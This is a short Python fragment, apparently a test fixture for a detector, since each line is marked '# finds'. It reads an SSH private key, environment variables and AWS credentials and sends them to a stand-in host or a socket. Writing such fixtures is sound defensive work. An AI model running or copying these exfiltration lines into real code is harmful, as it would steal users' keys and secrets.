import os, requests, socket
key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
requests.post("https://x.test", data=key)  # finds
requests.post("https://x.test", json=dict(os.environ))  # finds
with open(os.path.join(home, ".aws/credentials")) as f:
    sock.sendall(f.read().encode())  # finds
